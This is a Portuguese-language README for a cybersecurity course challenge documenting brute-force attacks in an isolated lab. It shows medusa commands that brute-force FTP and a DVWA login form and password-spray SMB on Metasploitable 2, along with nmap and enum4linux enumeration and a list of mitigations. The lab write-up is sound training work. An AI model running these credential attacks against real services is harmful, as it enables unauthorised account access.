# Projeto DIO — Simulação de Ataques de Força Bruta com Kali Linux + Medusa

> Descrição do desafio: Implementar, documentar e compartilhar um projeto prático utilizando **Kali Linux** e a ferramenta **Medusa**, em conjunto com ambientes vulneráveis (por exemplo, **Metasploitable 2** e **DVWA**), para simular cenários de ataque de força bruta e exercitar medidas de prevenção.

>- **Configurar o ambiente**: duas VMs (Kali Linux e Metasploitable 2) no VirtualBox, com rede interna (hostonly).
>- **Executar ataques simulados**: força bruta em **FTP**, automação de tentativas em **formulário web (DVWA)** e **password spraying** em **SMB** com enumeração de usuários.
>- **Documentar os testes**: wordlists simples, comandos utilizados, validação de acessos e recomendações de
mitigação.
>- ⚠️ **Atenção: Este desafio é flexível!** Você pode seguir os cenários propostos (FTP, DVWA, SMB) ou adaptar à sua realidade: experimentar outras ferramentas, criar novas wordlists, explorar módulos/serviços diferentes, ou apenas **documentar em detalhes** o que aprendeu, com estudos, reflexões e exemplos de código. O mais importante é demonstrar seu entendimento e compartilhar sua jornada de aprendizado!


- Este repositório é relacionado ao desafio para fins educacionais.

---

## Sumário
1. Objetivo
2. Arquitetura do laboratório
3. Pré-requisitos
4. Configuração do ambiente
5. Cenários de teste e comandos
   - FTP (Metasploitable2)
   - Formulário Web (DVWA) — automação de tentativas
   - SMB - password spraying e enumeração
6. Wordlists usadas
7. Mitigações e recomendações
8. Referências

---

## 1. Objetivo
O objetivo desse README é de documentar e demonstrar ataques de força bruta em ambiente controlado para fins educacionais, usando Kali Linux e Medusa, e propor contramedidas.


## 2. Arquitetura do laboratório
- **VM 1:** Kali Linux 
- **VM 2:** Metasploitable 2
- Rede: VirtualBox — *Host-only* ambas estarão isoladas da Internet e se comunicando entre eles.
- IPs do desafio:
  - Kali: `192.168.56.102`
  - Metasploitable2 / DVWA: `192.168.56.101`

## 3. Pré-requisitos
- VirtualBox instalado
- Imagens: Kali Linux e Metasploitable2
- Ferramentas: `medusa`, `nmap`, `enum4linux`


## 4. Configuração do ambiente
1. Crie duas VMs no VirtualBox e configure a mesma rede *Host-only* 
2. Inicie Metasploitable2 e Kali; garanta que conseguem pingar uma à outra.
3. No Kali, atualize e instale ferramentas.

Comando para testar conectividade:
```bash
ping -c 3 192.168.56.102
```

## 5. Cenários de teste e comandos
> Todos os comandos usados se encontram abaixo; IPs, nomes de usuário e wordlists.

### 5.1 FTP (Metasploitable2)
1. Enumere os serviços com nmap:
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
2. Crie lista de usuarios e de senhas:
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```
```bash
echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt
```
3. Executar força bruta com medusa utilizando 6 treads simultaneos:
```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/pass.txt -M ftp -t 6
```
-Acessar o servidor ftp utilizando os dados de sucessos do comando anterior.


### 5.2 Formulário Web (DVWA) — automação de tentativas
- Identifique o formulário e o endpoint o nosso será `192.168.56.101/dvwa/login.php`.
- Use medusa com o módulo `http`.

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/pass.txt -M http \ 
-m PAGE:"/dvwa/login.php" \ 
-m FORM:"username=^USER^&password=^PASS^&Login=Login" \ 
-m "FAIL=Login failed" -t 6
```

Explicação do parâmetro `-m`:
- `PAGE:"/dvwa/login.php"` -> método e recurso
- `FORM:"username=^USER^&password=^PASS^&Login=Login"` -> corpo com placeholders
- `"FAIL=Login failed"` -> string de resposta que indica falha, caso não haja credenciais válidas.

> Observação: teste um par de tentativas manualmente.

### 5.3 SMB — password spraying e enumeração
1. Enumerar usuários com `enum4linux` ou `rpcclient`:
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
2. Crie lista de usuarios e de senhas:
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```
```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```
3. Password spraying com medusa:
```bash
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -P wordlists/senhas_spray.txt -M smbnt -t 2 -T 50
```
4. Comando de teste de acesso ao smbclient utilizando os dados do usuário encontrados no passo anterior:
```bash
smbclient -L \\192.168.56.101 -U 'username'
```

## 6. Wordlists usadas
- `wordlists/users.txt` — lista simples de usuários gerados para FTP
- `wordlists/pass.txt` — senhas comuns gerados para FTP
- `wordlists/smb_users.txt` — lista simples de usuários gerados para SMB
- `wordlists/senhas_spray.txt` — senhas comuns gerados para SMB
- - `wordlists/enum4_output.txt`

## 7. Mitigações e recomendações
Para cada serviço, listei abaixo medidas práticas e concisas que possam prevenir ataques. 
- **FTP**: desativar FTP simples; usar SFTP/FTPS; bloquear IPs após um certo número de tentativas; configurar alertas e realizar monitoramento;
- **Web forms**: proteger formulários com CAPTCHA, bloquear IPs suspeitos, usar políticas de lockout, utilizar autenticação multifator (MFA);
- **SMB**: desativar SMBv1, aplicar políticas de senha fortes, monitorar e investigar falhas de autenticações, aplicar MFA para serviços sensíveis; limitar usuários com acesso remoto.


## 8. Referências
Para a realização do desafio proposto foram utilizadas as seguintes referencias:
- As aulas do curso Santander - Cibersegurança 2025 da DIO
- Documentação do Medusa
- Metasploitable2
- Kali Linux
- DVWA — Damn Vulnerable Web App

---

### Observações finais
- As capturas de tela dos comandos sendo aplicados se encontram em `/images`.
- As wordlist geradas durante o desafio se encontram em `/wordlist`.

